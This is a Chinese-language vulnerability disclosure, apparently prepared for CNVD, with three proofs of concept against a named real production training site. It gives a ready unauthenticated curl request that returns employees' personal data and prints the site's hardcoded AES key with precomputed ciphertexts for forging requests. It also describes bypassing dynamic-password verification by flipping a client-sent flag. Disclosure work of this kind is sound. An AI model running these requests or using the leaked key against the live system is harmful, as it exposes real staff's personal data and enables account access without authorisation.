# CNVD 漏洞 PoC（真实环境实测证据）

> 目标系统：mooc.ctt.cn（中国烟草网络学院）
> 所有 PII 已脱敏（姓名/手机号/工号用占位符）
> 实测日期：2026-12-09

## PoC 1：getMemberInfo 未授权访问 + PII 泄露（严重）

### 请求（无任何认证）

```bash
curl 'https://mooc.ctt.cn/api/v1/human/member/getMemberInfo?memberId=<任意memberId>' \
  -H 'Accept: application/json'
```

### 响应（脱敏）

```json
{
  "age": 39,
  "dutyName": "员工",
  "dutyPropertyName": "专卖管理",
  "fullName": "<脱敏姓名>",
  "id": "707e08fe-726c-11e6-99f3-00163e005637",
  "jobNo": "<脱敏工号>",
  "organization": {"id": "8a99d58c5ab802a2015acad2c44e42df", "name": "专卖办"},
  "phoneNumber": "<脱敏手机号>",
  "rankName": "无",
  "sex": 0
}
```

### 鉴权对比（证明只有该接口漏鉴权）

| 接口（均无 token） | 响应 |
|---|---|
| `human/member/getMemberInfo` | ✅ **返回完整 PII（未鉴权）** |
| `human/task` | `errorCode 900000 Invalid input`（有鉴权） |
| `course-study/subject/chapter-progress` | `errorCode 0 Access is Denied`（有鉴权） |

### 泄露字段

`fullName`（姓名）、`phoneNumber`（手机号）、`age`（年龄）、`dutyName`/`dutyPropertyName`（职务/岗位属性）、`organization`（组织名称+ID）、`jobNo`（工号）、`sex`（性别）。

---

## PoC 2：AES-128-ECB 弱加密 + 密钥硬编码（高危）

### 请求加密方案

```
cipher_field = base64( AES-128-ECB( PKCS7(field) ) )   # key = d8cg8gVakEq9Agup（硬编码）
```

### 确定性验证（相同明文 → 相同密文）

```
enc('login-by-user') 两次结果：
  JZNm+1f9txtGtiE0oRMJ1g== == JZNm+1f9txtGtiE0oRMJ1g==  （完全相同）
```

### 小值域字段字典（可离线预计算）

```
login-by-user -> JZNm+1f9txtGtiE0oRMJ1g==
login-by-face -> yVtYpNXXXpfxRAY7zm3law==
全行业         -> yxPwrHJ+ywvBrl/L/ddZGw==
（client_id=999、displayDynamic、captcha 等同样固定）
```

### 影响

ECB 无 IV（确定性）+ 字段独立加密（可拼接）+ 无 MAC（无法检测篡改）+ 密钥硬编码 = 攻击者可**离线伪造任意请求**。

---

## PoC 3：displayDynamic 认证绕过（中高危）

### 验证（false/true 均能换票）

```bash
POST /oauth/api/v1/app-login
字段 AES 加密后，displayDynamic=false 或 true 均返回：
{"access_token":"<token>","token_type":"Bearer","expires_in":2592000,"userid":"...","loginToken":"..."}
```

### 影响

`displayDynamic`（控制是否要求动态口令/短信验证）由客户端传值，服务端不校验 → 绕过"动态口令二次验证"设计。

---

## 复现环境

- 目标：`https://mooc.ctt.cn`（中国烟草网络学院，真实生产系统）
- 无需任何账号/凭证（PoC 1）；PoC 2/3 需一个有效账号（或仅需脱壳提取密钥）
- 无频率限制（待验证），无 IP 白名单
